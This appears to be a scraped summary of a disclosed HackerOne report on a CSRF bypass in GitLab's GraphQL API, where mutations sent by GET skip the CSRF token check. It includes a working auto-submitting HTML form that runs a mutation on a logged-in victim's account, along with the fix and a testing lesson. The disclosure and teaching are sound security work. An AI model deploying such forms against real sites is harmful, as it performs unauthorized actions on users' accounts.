# HackerOne #1122408 - GitLab: CSRF on /api/graphql via GET (X-CSRF-Token bypass)
Source: https://hackerone.com/reports/1122408
Reporter: az3z3l (Yaswant) | Disclosed 2021-08-02 | Severity High (7~8.9) | Bounty $3,370 | Fixed GitLab 14.0.2
Scraped: 2026-11-29

## Bug (HTTP method confusion)
GitLab prevents CSRF on GraphQL mutations by requiring a POST with an `X-CSRF-Token` header. The
flaw: when the SAME mutation is sent as a **GET** request, the backend does NOT expect/validate the
`X-CSRF-Token` header -> the existing CSRF protection is bypassed. A regular HTML form can issue GET,
so a cross-site auto-submitting GET form executes arbitrary authenticated mutations.

## PoC (auto-submitting GET form running a mutation)
```html
<meta name="referrer" content="no-referrer">
<form action="https://gitlab.com/api/graphql/" id="csrf-form" method="GET">
  <input name="query" value="mutation CreateSnippet($input: CreateSnippetInput!) {
      createSnippet(input: $input) { errors snippet { webUrl __typename } ... } }">
  <input name="variables" value='{"input":{"title":"Tesssst Snippet","description":"Hello World",
      "visibilityLevel":"public","blobActions":[{"action":"create","previousPath":"readme.md",
      "content":"reading this.md","filePath":"readme.md"}],"uploadedFiles":[],"projectPath":""}}'>
</form>
<script>document.getElementById("csrf-form").submit()</script>
```
Victim (logged into GitLab) opens the page -> a snippet is created on their account. Any mutation
works (createSnippet shown; the primitive is general).

## Expected fix
The backend must validate CSRF tokens for GET requests too (don't scope the token check to POST).
Patched in 14.0.2. (Note: the bug was introduced by a change ~1 month before the report, so earlier
tests had found it not vulnerable - method-confusion regressions re-appear.)

## Pattern / lesson
**HTTP method/verb confusion is a first-class CSRF bypass**: if a state-changing operation is also
accepted over a method the CSRF filter does NOT guard (GET, HEAD, OPTIONS), the token check is
skipped entirely. On GraphQL this is system-wide (every mutation). Always retry a protected POST as
GET (query/variables in the query string) and as HEAD. Cross-ref: Checkmarx (GitHub HEAD-as-POST).
```
